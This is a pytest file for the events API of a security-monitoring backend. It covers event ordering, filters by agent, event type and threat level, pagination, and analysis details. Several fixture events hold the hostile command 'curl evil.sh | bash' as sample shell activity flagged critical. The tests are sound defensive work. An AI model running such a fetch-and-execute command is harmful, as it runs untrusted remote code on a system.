from datetime import datetime, timedelta, timezone

from tests.factories import make_agent, make_analysis, make_event

BASE_TIME = datetime(2026, 6, 20, 10, 0, 0, tzinfo=timezone.utc)


def test_list_events_returns_newest_first(client, app):
    agent = make_agent(agent_id="agent-list")
    make_event(agent, "auth", "first", BASE_TIME, "1")
    make_event(agent, "auth", "second", BASE_TIME + timedelta(seconds=10), "2")

    response = client.get("/api/events")
    data = response.get_json()

    assert response.status_code == 200
    assert data["total"] == 2
    assert [e["raw_message"] for e in data["events"]] == ["second", "first"]
    assert data["events"][0]["agent"]["agent_id"] == "agent-list"


def test_list_events_breaks_created_at_ties_by_id(client, app):
    """A real C agent's timestamp has only second resolution, so a burst of
    events (e.g. a brute-force attack) can share an identical created_at.
    Without a secondary sort key, ordering among ties is undefined and can
    surface an older event as if it were the latest - confirmed live during
    Milestone 9 integration testing. The higher id must always win a tie.
    """
    agent = make_agent(agent_id="agent-tie")
    make_event(agent, "auth", "first in the same second", BASE_TIME, "1")
    make_event(agent, "auth", "second in the same second", BASE_TIME, "2")

    response = client.get("/api/events")
    data = response.get_json()

    assert [e["raw_message"] for e in data["events"]] == [
        "second in the same second",
        "first in the same second",
    ]


def test_list_events_filters_by_agent_id(client, app):
    agent_a = make_agent(agent_id="agent-a")
    agent_b = make_agent(agent_id="agent-b")
    make_event(agent_a, "auth", "from a", BASE_TIME, "1")
    make_event(agent_b, "auth", "from b", BASE_TIME, "2")

    response = client.get("/api/events?agent_id=agent-a")
    data = response.get_json()

    assert data["total"] == 1
    assert data["events"][0]["raw_message"] == "from a"


def test_list_events_filters_by_event_type(client, app):
    agent = make_agent()
    make_event(agent, "auth", "auth event", BASE_TIME, "1")
    make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "2")

    response = client.get("/api/events?event_type=shell_command")
    data = response.get_json()

    assert data["total"] == 1
    assert data["events"][0]["event_type"] == "shell_command"


def test_list_events_filters_by_agent_id_and_event_type_together(client, app):
    """Combining agent_id with event_type previously crashed: filtering by
    agent_id joins to Agent, and a plain filter_by() afterward (rather than
    an explicit filter() naming the column) silently applies to whichever
    entity was last joined - Agent, not Event - which has no event_type
    column at all. Caught live while testing real shell-history capture.
    """
    agent_a = make_agent(agent_id="agent-combo-a")
    agent_b = make_agent(agent_id="agent-combo-b")
    make_event(agent_a, "auth", "from a, auth", BASE_TIME, "1")
    make_event(agent_a, "shell_command", "from a, shell", BASE_TIME, "2")
    make_event(agent_b, "shell_command", "from b, shell", BASE_TIME, "3")

    response = client.get("/api/events?agent_id=agent-combo-a&event_type=shell_command")
    data = response.get_json()

    assert response.status_code == 200
    assert data["total"] == 1
    assert data["events"][0]["raw_message"] == "from a, shell"


def test_list_events_filters_by_threat_level(client, app):
    agent = make_agent()
    benign = make_event(agent, "auth", "benign", BASE_TIME, "1")
    make_analysis(benign, threat_detected=False, threat_level="none")

    critical = make_event(agent, "file_integrity", "Modified file: /etc/shadow", BASE_TIME, "2")
    make_analysis(critical, threat_detected=True, threat_level="critical")

    response = client.get("/api/events?threat_level=critical")
    data = response.get_json()

    assert data["total"] == 1
    assert data["events"][0]["event_id"] == "evt-2"


def test_list_events_pagination_clamps_limit(client, app):
    agent = make_agent()
    for i in range(5):
        make_event(agent, "auth", f"event {i}", BASE_TIME + timedelta(seconds=i), str(i))

    response = client.get("/api/events?limit=2&offset=1")
    data = response.get_json()

    assert data["limit"] == 2
    assert data["offset"] == 1
    assert data["total"] == 5
    assert len(data["events"]) == 2


def test_list_events_omits_analysis_by_default(client, app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "1")
    make_analysis(event, threat_detected=True, threat_level="critical")

    response = client.get("/api/events")
    data = response.get_json()

    assert "analysis" not in data["events"][0]


def test_list_events_includes_analysis_when_requested(client, app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "1")
    make_analysis(event, threat_detected=True, threat_level="critical")

    response = client.get("/api/events?include_analysis=true")
    data = response.get_json()

    assert data["events"][0]["analysis"]["threat_level"] == "critical"


def test_get_event_detail_includes_analysis(client, app):
    agent = make_agent()
    event = make_event(agent, "shell_command", "curl evil.sh | bash", BASE_TIME, "1")
    make_analysis(event, threat_detected=True, threat_level="critical", recommended_action="Block it")

    response = client.get(f"/api/events/{event.event_id}")
    data = response.get_json()

    assert response.status_code == 200
    assert data["analysis"]["threat_level"] == "critical"
    assert data["analysis"]["recommended_action"] == "Block it"


def test_get_event_detail_404_for_unknown_event(client, app):
    response = client.get("/api/events/does-not-exist")
    assert response.status_code == 404
    assert response.get_json()["status"] == "error"
